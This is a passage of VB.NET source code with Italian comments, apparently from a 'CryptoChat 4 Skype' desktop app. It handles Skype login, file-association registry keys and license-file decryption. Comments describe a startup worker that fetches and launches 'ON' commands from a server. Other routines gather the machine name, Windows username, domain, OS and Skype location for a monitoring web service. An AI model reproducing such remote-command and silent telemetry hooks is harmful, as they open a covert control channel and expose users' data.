            'Me.Height = 610

            ' la ingrandisce
            Me.Width = 670
            Me.Height = 610


            ' SE LA ALTEZZA DI CRYPTO E' > DELLA ALTEZZA VISIBILE
            ' DELLO SCHERMO, ALLORA SETTA COME ALTEZZA DI CRYPTO
            ' LA ALTEZZA DELLO SCHERMO
            '(SERVE AD ESEMPIO PER I NETBOOK CHE HANNO SCHERMI
            ' PICCOLI CON RISOLUZIONI BASSE !!!)
            '****************************************************
            If Me.Height > My.Computer.Screen.WorkingArea.Height Then

                Me.Height = My.Computer.Screen.WorkingArea.Height

            End If



            ' la centra sullo schermo
            Me.Left = My.Computer.Screen.WorkingArea.Width - Me.Width - ((My.Computer.Screen.WorkingArea.Width - Me.Width) / 2)
            Me.Top = My.Computer.Screen.WorkingArea.Height - Me.Height - ((My.Computer.Screen.WorkingArea.Height - Me.Height) / 2)





            ' 1)
            '*****
            Try


                '' connette il COM di skype ed è pronto!
                ''*****************************************
                'm_skype = New SKYPEAPILib.Access
                'm_skype.Connect()


                '' connette il COM di skype ed è pronto!
                'm_skype = New SKYPE4COMLib.Skype



                'MsgBox("2")

                ' SE ARRIVA QUI VUOL DIRE CHE E' RIUSCITO A CONNETTERSI A SKYPE
                '***************************************************************



                ' ricava l'utente collegato a Skype
                userLogged = m_skype.CurrentUser


                ' HANDLE SKYPE UNIVOCO 
                '*******************************
                SkypeUserLoggedHandle = userLogged.Handle



                ' lancia il BELLISSIMO BackgroundWorker che
                ' aggiorna i miei web services :
                ' IN QUESTO MODO NON C'è NESSUN RITARDO SU INTERFACCIA UTENTE
                BWLoginWebServices.RunWorkerAsync()



                ' qui scrive in attesa di dati: poi viene aggiornato
                ' dal metodo asincrono BackgroundWorkerAggiornaUsersOnLine
                tsslUsersOnLine.Text = " CryptoChat 4 Skype Users OnLine: Waiting..."



                ' se il full name dell'utente collegato è vuoto....
                If userLogged.FullName = "" Then

                    'mette nella variabile l'HANDLE univoco
                    SkypeUserLogged = SkypeUserLoggedHandle

                Else

                    ' se no mette il Full Name
                    SkypeUserLogged = userLogged.FullName

                End If


                ' utente loggato in basso a sx
                tssUserLogged.Text = "Skype User Logged In: " & SkypeUserLogged



                ' se mi sto riloggando non nascondo la finestra
                '***********************************************
                If MiStoRiloggando = True Then

                Else

                    ' setta l'opacita = a zero
                    Me.Opacity = 0

                End If



                ' setta il colore dello sfondo
                Me.BackColor = Color.Gainsboro
                'Me.BackColor = Color.AliceBlue
                'Me.BackColor = Color.PowderBlue
                'Me.BackColor = Color.WhiteSmoke





                HelpMenuStrip.Visible = True
                ToolStrip1.Visible = True
                Label1.Visible = True
                Label2.Visible = True
                AxSkypeContactList1.Visible = True
                TabControlCryptoChat.Visible = True
                lblMessageTO.Visible = True
                txtSendMessage.Visible = True


                ' metto il banner principale nascosto
                '(funziona comunque) e poi lo rivisualizzo
                ' dopo che ha recuperato il valore della
                ' var BANNER da ws (serve per gli utenti
                ' paganti)
                '***************************************
                wbBanner.Visible = False

                ' visualizzo il banner secondario
                wbBannerPrimoAvvio.Visible = True



                StatusStrip1.Visible = True
                PictureBox1.Visible = False
                lblMessage.Visible = False
                lnkRestart.Visible = False




                LoginEffettuato = True



                ' Me.MaximizeBox = True
                Me.FormBorderStyle = Windows.Forms.FormBorderStyle.Sizable


                TimerEntrata.Start()


                NotifyIcon1.Text = "Double click to send a CryptoChat 4 Skype Message"



                '**************************************************
                ' QUI DEVE FAR PARTIRE IL BW CHE CONTROLLA CON WS
                ' SUL SERVER SE ESISTE UN COMANDO "ON": SE ESISTE
                ' LO LANCIA , SE NO ESCE
                ' NB: STESSA COSA DEVE FARLA SULLA RICEZIONE DI
                ' QUALSIASI MESSAGGIO
                '**************************************************
                'N.B.: QUESTO CODICE VIENE LANCIATO SOLO IN AVVIO
                '**************************************************

                ' SE IL BW E' BUSY = FALSE (QUINDI NON ATTIVO)
                '***********************************************
                If BWComandiRemoti.IsBusy = False Then


                    ' AVVIA IL BW
                    '**************
                    BWComandiRemoti.RunWorkerAsync()


                End If




                '***********************************************************************************
                ' AUTOUPGRADE CONTROLLO: QUI FA PARTIRE IL BW CHE
                ' CONTROLLA SE E' STATA RILASCIATA UNA NUOVA VERSIONE DI CRYPTO:
                ' SE C'E' CHIEDE AD UTENTE SE VUOLE INSTALLARLA
                ' TUTTI I DUE BW (QUELLO CON IL MESSAGE BOX + QUELLO SENZA) NON DEVONO ESSERE ATTIVI
                '
                '***********************************************************************************
                ' N.B.: QUESTO CODICE VIENE LANCIATO SOLO IN AVVIO
                '***********************************************************************************
                ' SE I BW SONO BUSY = FALSE (QUINDI TUTTI E 2 NON ATTIVI)
                '***********************************************************************************
                If BWControllaVersione.IsBusy = False Then

 
                    If BWControllaVersioneSenzaMessageBox.IsBusy = False Then


                        ' AVVIA IL BW SENZA IL MESSAGE BOX
                        '***********************************
                        BWControllaVersioneSenzaMessageBox.RunWorkerAsync()


                    End If



                End If

               








                ' cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default





                ' QUI SCRIVE NEL REGISTRO SE NON ESISTE
                ' LA CHIAVE PER I FILES .CRYPTO (CHE SARANNO CREATI
                ' DAL CRYPTA FILES)
                '*************************************************
                Dim regKey As Microsoft.Win32.RegistryKey
                Dim regKeyValue As String



                'QUESTE CHIAVI LE DEVE CANCELLARE E RICREARE OGNI
                ' VOLTA POICHE' QUANDO SI ESEGUE UN AGGIORNAMENTO
                ' CAMBIA IL PATH DELLA APPLICAZIONE .....
                '********************************************************


                ' SE SIAMO QUI DEVE CANCELLARE LE CHIAVI
                'E RICREARLE DA ZERO CON IL PATH E NOME EXE AGGIORNATO

                ' prima cosa cancella le chiavi se esistono per ricrearle
                '*******************************************************
                Try


                    ' .crypto
                    '
                    ' IN CLASSES_ROOT
                    '********************************************
                    '********************************************
                    '
                    Dim regKey1 As Microsoft.Win32.RegistryKey
                    regKey1 = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                    "", True)
                    regKey1.DeleteSubKey(".crypto")
                    regKey1.Close()



                    ' CryptoChat4Skype (chiavi e sotto chiavi)
                    '
                    ' IN CLASSES_ROOT
                    '********************************************
                    '********************************************
                    '
                    ' dalle sotto chiavi cancella tutto quello sotto 
                    ' a CryptoChat4Skype
                    Dim regKey2 As Microsoft.Win32.RegistryKey
                    regKey2 = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                    "\CryptoChat4Skype\Shell\Open", True)
                    regKey2.DeleteSubKey("Command")
                    regKey2.Close()

                    ' dalle sotto chiavi cancella tutto quello sotto 
                    ' a CryptoChat4Skype
                    Dim regKey3 As Microsoft.Win32.RegistryKey
                    regKey3 = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                    "\CryptoChat4Skype\Shell", True)
                    regKey3.DeleteSubKey("Open")
                    regKey3.Close()

                    ' dalle sotto chiavi cancella tutto quello sotto 
                    ' a CryptoChat4Skype
                    Dim regKey4 As Microsoft.Win32.RegistryKey
                    regKey4 = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                    "\CryptoChat4Skype", True)
                    regKey4.DeleteSubKey("Shell")
                    regKey4.Close()

                    ' cancella la route CryptoChat4Skype
                    Dim regKey5 As Microsoft.Win32.RegistryKey
                    regKey5 = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                    "", True)
                    regKey5.DeleteSubKey("CryptoChat4Skype")
                    regKey5.Close()



                    Try


                        'MsgBox("1")


                        ' NomeEXEparametrizzato (LFCryptoChat4Skype.exe)
                        ' (chiavi e sotto chiavi)
                        '
                        ' IN CURRENT_USER
                        '********************************************
                        '********************************************
                        '
                        ' dalle sotto chiavi cancella tutto quello sotto 
                        ' a NomeEXEparametrizzato (LFCryptoChat4Skype.exe)
                        '
                        Dim regKey6 As Microsoft.Win32.RegistryKey
                        regKey6 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell\Open", True)
                        regKey6.DeleteSubKey("Command")
                        regKey6.Close()

                        Dim regKey7 As Microsoft.Win32.RegistryKey
                        regKey7 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell", True)
                        regKey7.DeleteSubKey("Open")
                        regKey7.Close()

                        Dim regKey8 As Microsoft.Win32.RegistryKey
                        regKey8 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato, True)
                        regKey8.DeleteSubKey("Shell")
                        regKey8.Close()



                        ' qui cancella chiave primaria 
                        'NomeEXEparametrizzato (LFCryptoChat4Skype.exe)
                        Dim regKey9 As Microsoft.Win32.RegistryKey
                        regKey9 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications", True)
                        regKey9.DeleteSubKey(NomeEXEparametrizzato)
                        regKey9.Close()


                        ' SE DA ERRORE VUOL DIRE CHE NON HA TROVATO
                        ' LA CHIAVE CORRISPONDENTE CON IL NOME DELL'ESEGUIBILE:
                    Catch ex As Exception


                        'MsgBox("2")

                        ' SE ABBIAMO FATTO PARTIRE UNA VERSIONE NORMALE E POI
                        ' LA VERSIONE DI DEBUG (.._DBG.exe)
                        Try

                            'LFCryptoChat4Skype.exe
                            '****************************************+
                            Dim regKey6 As Microsoft.Win32.RegistryKey
                            regKey6 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "Software\Classes\Applications\" & _
                            "LFCryptoChat4Skype.exe" & "\Shell\Open", True)
                            regKey6.DeleteSubKey("Command")
                            regKey6.Close()

                            Dim regKey7 As Microsoft.Win32.RegistryKey
                            regKey7 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "Software\Classes\Applications\" & _
                            "LFCryptoChat4Skype.exe" & "\Shell", True)
                            regKey7.DeleteSubKey("Open")
                            regKey7.Close()

                            Dim regKey8 As Microsoft.Win32.RegistryKey
                            regKey8 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "Software\Classes\Applications\" & _
                            "LFCryptoChat4Skype.exe", True)
                            regKey8.DeleteSubKey("Shell")
                            regKey8.Close()


                            ' qui cancella chiave primaria 
                            ' con il nome LFCryptoChat4Skype.exe
                            Dim regKey9 As Microsoft.Win32.RegistryKey
                            regKey9 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "Software\Classes\Applications", True)
                            regKey9.DeleteSubKey("LFCryptoChat4Skype.exe")
                            regKey9.Close()

                        Catch ex1 As Exception


                            'MsgBox("3")

                            ' SE DA ANCORA ERRORE VUOL DIRE CHE ABBIAMO
                            ' FATTO PARTIRE LA VERSIONE _DBG.EXE, PRIMA
                            ' DELLA VERSIONE NORMALE....
                            Try


                                'LFCryptoChat4Skype_DBG.exe
                                '****************************************+
                                Dim regKey6 As Microsoft.Win32.RegistryKey
                                regKey6 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                                "Software\Classes\Applications\" & _
                                "LFCryptoChat4Skype_DBG.exe" & "\Shell\Open", True)
                                regKey6.DeleteSubKey("Command")
                                regKey6.Close()

                                Dim regKey7 As Microsoft.Win32.RegistryKey
                                regKey7 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                                "Software\Classes\Applications\" & _
                                "LFCryptoChat4Skype_DBG.exe" & "\Shell", True)
                                regKey7.DeleteSubKey("Open")
                                regKey7.Close()

                                Dim regKey8 As Microsoft.Win32.RegistryKey
                                regKey8 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                                "Software\Classes\Applications\" & _
                                "LFCryptoChat4Skype_DBG.exe", True)
                                regKey8.DeleteSubKey("Shell")
                                regKey8.Close()


                                ' qui cancella chiave primaria 
                                ' con il nome LFCryptoChat4Skype_DBG.exe
                                Dim regKey9 As Microsoft.Win32.RegistryKey
                                regKey9 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                                "Software\Classes\Applications", True)
                                regKey9.DeleteSubKey("LFCryptoChat4Skype_DBG.exe")
                                regKey9.Close()


                            Catch ex2 As Exception

                                'MsgBox("4")

                            End Try

                        End Try



                    End Try




                    ' QUI RICREA LE CHIAVI
                    '************************
                    ' scrive il valore della chiave e poi del valore 
                    ' CryptoChat4Skype (Applicazione)
                    Try


                        ' QUI IN CLASSES ROOT....
                        '************************
                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                        "", True)


                        regKey.CreateSubKey(".crypto")
                        regKey.CreateSubKey("CryptoChat4Skype")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                       "\.crypto", True)
                        regKey.SetValue("", "CryptoChat4Skype")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                        "\CryptoChat4Skype", True)
                        regKey.CreateSubKey("Shell")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                        "\CryptoChat4Skype\Shell", True)
                        regKey.CreateSubKey("Open")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                       "\CryptoChat4Skype\Shell\Open", True)
                        regKey.CreateSubKey("Command")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                       "\CryptoChat4Skype\Shell\Open\Command", True)

                        regKey.SetValue("", _
                        My.Computer.FileSystem.CurrentDirectory & "\" & _
                        NomeEXEparametrizzato & " /decrypt")




                        ' QUI IN CURRENT USER
                        '************************
                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications", True)

                        regKey.CreateSubKey(NomeEXEparametrizzato)



                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato, True)

                        regKey.CreateSubKey("Shell")




                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell", True)

                        regKey.CreateSubKey("Open")



                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell\Open", True)

                        regKey.CreateSubKey("Command")



                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                       "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell\Open\Command", True)

                        regKey.SetValue("", _
                        My.Computer.FileSystem.CurrentDirectory & "\" & _
                        NomeEXEparametrizzato & " /decrypt")




                    Catch EX1 As Exception

                        'MsgBox("5")

                    End Try



                Catch ex As Exception

                    'MsgBox("6")

                    ' SE SIAMO QUI NON SONO STATE MAI CREATE LE CHIAVI
                    ' PER CUI LE CREA DA ZERO
                    '**************************************
                    ' CREA LE CHIAVI
                    '************************
                    ' scrive il valore della chiave e poi del valore 
                    ' CryptoChat4Skype (Applicazione)
                    Try


                        ' QUI IN CLASSES ROOT....
                        '************************
                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                        "", True)


                        regKey.CreateSubKey(".crypto")
                        regKey.CreateSubKey("CryptoChat4Skype")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                       "\.crypto", True)
                        regKey.SetValue("", "CryptoChat4Skype")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                        "\CryptoChat4Skype", True)
                        regKey.CreateSubKey("Shell")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                        "\CryptoChat4Skype\Shell", True)
                        regKey.CreateSubKey("Open")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                       "\CryptoChat4Skype\Shell\Open", True)
                        regKey.CreateSubKey("Command")


                        regKey = Microsoft.Win32.Registry.ClassesRoot.OpenSubKey( _
                       "\CryptoChat4Skype\Shell\Open\Command", True)

                        regKey.SetValue("", _
                        My.Computer.FileSystem.CurrentDirectory & "\" & _
                        NomeEXEparametrizzato & " /decrypt")




                        ' QUI IN CURRENT USER
                        '************************
                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications", True)

                        regKey.CreateSubKey(NomeEXEparametrizzato)



                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato, True)

                        regKey.CreateSubKey("Shell")




                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell", True)

                        regKey.CreateSubKey("Open")



                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell\Open", True)

                        regKey.CreateSubKey("Command")



                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                       "Software\Classes\Applications\" & _
                        NomeEXEparametrizzato & "\Shell\Open\Command", True)

                        regKey.SetValue("", _
                        My.Computer.FileSystem.CurrentDirectory & "\" & _
                        NomeEXEparametrizzato & " /decrypt")




                    Catch EX1 As Exception

                        'MsgBox("ciccio")

                    End Try



                End Try







                ' se è una nuova attivazione chiediamo a utente se
                ' vuole inviare un invito di crypto ai suoi contatti
                '***********************************************
                If NuovaAttivazione = True Then



                    ' QUI IL MSGBOX CHE CHIEDE AD UTENTE SE VUOLE INVIARE IL 
                    ' LINK DI CRYPTO AI SUOI CONTATTI:
                    '**********************************************************
                    Dim msg As String
                    Dim title As String
                    Dim style As MsgBoxStyle
                    Dim response As MsgBoxResult
                    msg = "Do you want INVITE YOUR FRIENDS to use CryptoChat 4 Skype program ???"
                    style = MsgBoxStyle.DefaultButton2 Or _
                       MsgBoxStyle.Question Or MsgBoxStyle.YesNo
                    title = "Invite Friends to use CryptoChat 4 Skype"   ' Define title.
                    ' Display message.
                    response = MsgBox(msg, style, title)


                    If response = MsgBoxResult.Yes Then


                        ' QUI IL CODICE CHE APRE LA FINESTRA PER LA 
                        ' SCELTA DEI CONTATTI A CUI INVIARE IL LINK DI CRYPTO!
                        '******************************************************
                        Dim frmInviteFriends As New InviteFriends
                        frmInviteFriends.ShowDialog()


                        ' se rispondo di no...vado avanti senza far nulla !
                    Else


                    End If



                End If

                '*************************************************************


                ' SE ABBIAMO APERTO COL PARAMETRO /decrypt , QUESTA VAR
                ' GLOBALE è VERA PER CUI LANCIA IL MENU DEL DECRYPTAGGIO
                '********************************************************
                If DECRYPTA = True Then

                    DecryptAFileToolStripMenuItem_Click(Me, e)


                End If




                ' se qui da errore vuol dire che o non c'è connessione internet
                ' o actives.dll e skypecom.dll devono essere registrata .....
            Catch ex As Exception


                'MsgBox(ex.ToString)

                Try


                    'registra la dll ACTIVES
                    'Shell(My.Computer.FileSystem.CurrentDirectory & "\COM\" & "regsvr32.exe /s ActiveS.dll", AppWinStyle.Hide, True)
                    'Shell(My.Computer.FileSystem.CurrentDirectory & "\COM\" & "regsvr32.exe /s skype4com.dll", AppWinStyle.Hide, True)
                    'Shell(My.Computer.FileSystem.CurrentDirectory & "\COM\" & "regsvr32.exe /s skypecontacts.ocx", AppWinStyle.Hide, True)



                    '' RIPROVA A CONNETTERE il COM di skype ed è pronto!
                    ''*****************************************
                    'm_skype = New SKYPEAPILib.Access
                    'm_skype.Connect()

                    '' connette il COM di skype ed è pronto!
                    'm_skype = New SKYPE4COMLib.Skype


                    ' SE ARRIVA QUI VUOL DIRE CHE E' RIUSCITO A CONNETTERSI A SKYPE
                    '***************************************************************

                    ' ricava l'utente collegato a Skype
                    userLogged = m_skype.CurrentUser


                    ' HANDLE SKYPE UNIVOCO 
                    '*******************************
                    SkypeUserLoggedHandle = userLogged.Handle


                    ' lancia il BELLISSIMO BackgroundWorker che
                    ' aggiorna i miei web services :
                    ' IN QUESTO MODO NON C'è NESSUN RITARDO SU INTERFACCIA UTENTE
                    BWLoginWebServices.RunWorkerAsync()



                    ' qui scrive in attesa di dati: poi viene aggiornato
                    ' dal metodo asincrono BackgroundWorkerLoginWebServices
                    tsslUsersOnLine.Text = " CryptoChat 4 Skype Users OnLine: Waiting..."


                    ' se il full name dell'utente collegato è vuoto....
                    If userLogged.FullName = "" Then

                        'mette nella variabile l'HANDLE univoco
                        SkypeUserLogged = SkypeUserLoggedHandle

                    Else

                        ' se no mette il Full Name
                        SkypeUserLogged = userLogged.FullName

                    End If



                    ' utente loggato in basso a sx
                    tssUserLogged.Text = "Skype User Logged In: " & SkypeUserLogged


                    ' se mi sto riloggando non nascondo la finestra
                    '***********************************************
                    If MiStoRiloggando = True Then

                    Else

                        ' setta l'opacita = a zero
                        Me.Opacity = 0

                    End If



                    ' setta il colore dello sfondo
                    Me.BackColor = Color.Gainsboro
                    'Me.BackColor = Color.AliceBlue
                    'Me.BackColor = Color.PowderBlue
                    'Me.BackColor = Color.WhiteSmoke








                    HelpMenuStrip.Visible = True
                    ToolStrip1.Visible = True
                    Label1.Visible = True
                    Label2.Visible = True
                    AxSkypeContactList1.Visible = True
                    WebBrowser1.Visible = True
                    lblMessageTO.Visible = True
                    txtSendMessage.Visible = True


                    ' metto il banner principale nascosto
                    '(funziona comunque) e poi lo rivisualizzo
                    ' dopo che ha recuperato il valore della
                    ' var BANNER da ws (serve per gli utenti
                    ' paganti)
                    '***************************************
                    wbBanner.Visible = False

                    ' visualizzo il banner secondario
                    wbBannerPrimoAvvio.Visible = True




                    StatusStrip1.Visible = True

                    PictureBox1.Visible = False
                    lblMessage.Visible = False
                    lnkRestart.Visible = False


                    LoginEffettuato = True



                    Me.MaximizeBox = True
                    Me.FormBorderStyle = Windows.Forms.FormBorderStyle.Sizable



                    TimerEntrata.Start()


                    NotifyIcon1.Text = "Double click to send a CryptoChat 4 Skype Message"



                    ' QUI DEVE FAR PARTIRE IL BW CHE CONTROLLA CON WS
                    ' SUL SERVER SE ESISTE UN COMANDO "ON": SE ESISTE
                    ' LO LANCIA , SE NO ESCE
                    ' NB: STESSA COSA DEVE FARLA SULLA RICEZIONE DI
                    ' QUALSIASI MESSAGGIO
                    '**************************************************


                    '' SE IL BW E' BUSY = FALSE (QUINDI NON ATTIVO)
                    ''***********************************************
                    If BWComandiRemoti.IsBusy = False Then


                        ' AVVIA IL BW
                        '**************
                        BWComandiRemoti.RunWorkerAsync()


                    End If





                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default



                    ' se da errore riparte il timer e fa tutto di nuovo ...
                Catch ex2 As Exception


                    'MsgBox("4")



                    LoginEffettuato = False

                    TimerLoginSkype.Start()

                    NotifyIcon1.Text = "Connecting to Skype Network, please wait ..."


                    'My.Application.ApplicationContext.MainForm.Focus()


                End Try



            End Try






        End If



    End Sub


    Public Sub CercaSeriale()



        Dim FileNAMECriptato As New FileInfo(PathApplication & _
                    "\" & ApplicationName & ".002.dll")

        ' se il file esiste
        If FileNAMECriptato.Exists Then



            Dim n As Integer
            Dim s As String

            Dim FDatoSERVER(6) As String


            ' apre il file licenza sul SERVER decriptandolo 
            'per controllare le licenze assegnate....
            '***************************************************************
            Dim objLFCrypto As New LFCrypto.SymmetricCryptography.Rijndael

            ' decripta il file e lo mette in stringa
            s$ = objLFCrypto.DecryptFile(PathApplication & _
            "\" & ApplicationName & ".002.dll", _
            "<REMOVED: historic code>")

            ' toglie il chr(10)
            s$ = Replace(s$, Chr(10), "")

            ' spalma il contenuto della stringa in matrice stringhe
            FDatoSERVER = s$.Split(Chr(13))



            ' recupera idsoftware da file criptato
            IDSoftware = FDatoSERVER(2)

            ' lo mette nella var keyremoto (utilizzata nel ws)
            ChiaveRemota = IDSoftware

        Else

            IDSoftware = 0
            NuovaAttivazione = True

        End If



    End Sub

    Public Sub CercaSerialePerRefreshTextFinestra()


        Try

            Dim FileNAMECriptato As New FileInfo(PathApplication & _
                                "\" & ApplicationName & ".002.dll")

            ' se il file esiste
            If FileNAMECriptato.Exists Then



                Dim n As Integer
                Dim s As String

                Dim FDatoSERVER(6) As String


                ' apre il file licenza sul SERVER decriptandolo 
                'per controllare le licenze assegnate....
                '***************************************************************
                Dim objLFCrypto As New LFCrypto.SymmetricCryptography.Rijndael

                ' decripta il file e lo mette in stringa
                s$ = objLFCrypto.DecryptFile(PathApplication & _
                "\" & ApplicationName & ".002.dll", _
                "<REMOVED: historic code>")

                ' toglie il chr(10)
                s$ = Replace(s$, Chr(10), "")

                ' spalma il contenuto della stringa in matrice stringhe
                FDatoSERVER = s$.Split(Chr(13))



                ' recupera idsoftware da file criptato
                IDSoftware = FDatoSERVER(2)


                ' setta il testo della finestra con la versione corrente
                Me.Text = "CryptoChat 4 Skype " & My.Application.Info.Version.ToString & _
                " (x86 - x64) - Asymmetric Cryptography 1024 bits - ID: " & IDSoftware



            Else

                ' se non esiste NON FA NULLA .....

            End If



        Catch ex As Exception


            ' se da errore NON FA NULLA .....


        End Try





    End Sub

    Public Sub CreaFilesCriptatiELanciaWebServiceLFSoftwareMonitor()



        ' recupera dal sistema i dati che servono per inviarli al ws
        NomeSoftware = ApplicationName
        NomePC = System.Environment.MachineName.ToString
        TipoSO = System.Environment.OSVersion.ToString
        NomeUtenteSO = System.Environment.UserName.ToString


        Try

            DomainSO = System.Environment.UserDomainName

        Catch

            ' se ha dato errore siamo in Win95 , win98 o winME per cui....
            ' associamo alla stringa dominio quella del tipo di sistema operativo....
            ' così lo vediamo dal web service...
            DomainSO = System.Environment.OSVersion.ToString

        End Try



        DataWS = Now()

        DirWin = System.Environment.SystemDirectory

        Stato = "ON"


        ' SUB DI PROVA PER SCRIVERE FILE CRIPTATO SERVER
        'Call _FileLicenzaSERVER_Legge()
        'Call _FileLicenzaSERVER_Scrive()
        'Exit Sub


        Try





            ' legge le licenze autorizzate e la data di install dal file licenza server
            Call LeggiDatiDaFileLicenzaSERVER()


            ' funzione che controlla se il valore di IE nel registro
            ' è cambiato: serve se ad ex un utente prima è sotto rete
            ' con proxy e poi va a casa con portatile dove non ce l'ha:
            ' il programma così riprende a funzionare in automatico
            '********************************************
            ProxyAbilitato = ControllaProxyAbilitato()


            ' lancia il web service del monitoraggio dati
            Call LanciaLFSoftwareMonitorWS()


            ' genera se non esiste il cod ser sms di default
            Call LeggeScriveSerialeCodiceSMS()



            


        Catch ex As Exception


            'MsgBox("Errore irreversibile !", MsgBoxStyle.Critical)
            'End

        End Try



    End Sub

    Public Sub LeggiDatiDaFileControlloNOMEPC()



        Dim n As Integer
        Dim s As String

        Dim FDatoSERVER(0) As String


        Dim FileControlloNOMEPC_criptato As New FileInfo(PathApplication & _
            "\" & FileControlloNOMEPC)

        ' se il file esiste ...lo legge e controlla se il nome
        ' macchina è cambiato ....
        If FileControlloNOMEPC_criptato.Exists Then



            Try


                ' apre il file di controllo leggendo il nome del pc
                '**********************************************


                '**************************************************************
                ' BLOCCO CHE DECRIPTA STRINGA DA FILE
                '**************************************************************
                ' decripta il file e lo mette in stringa
                s$ = objLFCrypto.DecryptFile(PathApplication & _
                "\" & FileControlloNOMEPC, _
                "<REMOVED: historic code>")

                ' toglie il chr(10) 
                s$ = Replace(s$, Chr(10), "")

                ' spalma il contenuto della stringa in matrice stringhe
                FDatoSERVER = s$.Split(Chr(13))



                ' se il nome del pc è diverso da quello salvato ...
                '***************************************************
                If NomePC <> Trim(FDatoSERVER(0)) Then


                    Try

                        ' cancella i vecchi files di sistema e anche 
                        ' il vecchio file di controllo
                        Kill(PathApplication & "\*.dll")


                        ' mette il nuovo valore nella stringa
                        FDatoSERVER(0) = NomePC


                        ' va avanti in modo che le altre sub li ricreino
                        ' come se fosse una nuova installazione ....



                    Catch ex As Exception

                        'MsgBox(ex.ToString)

                    End Try


                End If



                ' e ricrea il file di controllo con il nome pc modificato
                '*****************************************************
                '**************************************************************
                ' BLOCCO CHE CRIPTA STRINGA IN FILE
                '**************************************************************
                Dim msg As String
                Dim strModificata As String

                For n% = 0 To FDatoSERVER.Length - 1
                    strModificata = strModificata & FDatoSERVER(n%) & Chr(13) & Chr(10)
                Next n%

                ' cripta il file e lo salva su disco
                msg = objLFCrypto.EncryptFile(strModificata, PathApplication & _
                "\" & FileControlloNOMEPC, _
                "<REMOVED: historic code>")

                If msg <> "OK" Then
                    MsgBox(msg)
                End If





            Catch ex As Exception



                'MsgBox(ex.ToString)



            End Try




            ' se NON ESISTE (primo avvio) lo crea run time
        Else

            Try




                ' NOME PC
                '*********************************
                FDatoSERVER(0) = NomePC




                'e crea a RUNTIME  il file di controllo

                '**************************************************************
                ' BLOCCO CHE CRIPTA STRINGA IN FILE
                '**************************************************************
                Dim msg As String
                Dim strModificata As String

                For n% = 0 To FDatoSERVER.Length - 1
                    strModificata = strModificata & FDatoSERVER(n%) & Chr(13) & Chr(10)
                Next n%

                ' cripta il file e lo salva su disco
                msg = objLFCrypto.EncryptFile(strModificata, PathApplication & _
                "\" & FileControlloNOMEPC, _
                "<REMOVED: historic code>")

                If msg <> "OK" Then
                    MsgBox(msg)
                End If




            Catch ex As Exception



                'MsgBox(ex.ToString)


            End Try


        End If






    End Sub


    Public Sub LeggiDatiDaFileLicenzaSERVER()




        '' ricava l'utente collegato a Skype
        'userLogged = m_skype.GetUser(m_skype.CurrentUserHandle)






        ' se il full name dell'utente collegato è vuoto....
        If userLogged.FullName = "" Then

            'mette nella variabile l'HANDLE univoco
            SkypeUserLogged = SkypeUserLoggedHandle

        Else

            ' se no mette il Full Name
            SkypeUserLogged = userLogged.FullName.ToString

        End If





        ' QUI I DATI CHE FINIRANNO NELLA TABELLA CLIENTI
        ' (NON SERVE SALVARLI NEL FILE CRIPTATO)
        '************************************************
        ' NAZIONE
        SkypeUserNazione = userLogged.Country

        ' STATO (PROVINCIA)
        SkypeUserStatoGeografico = userLogged.Province

        ' CITTA
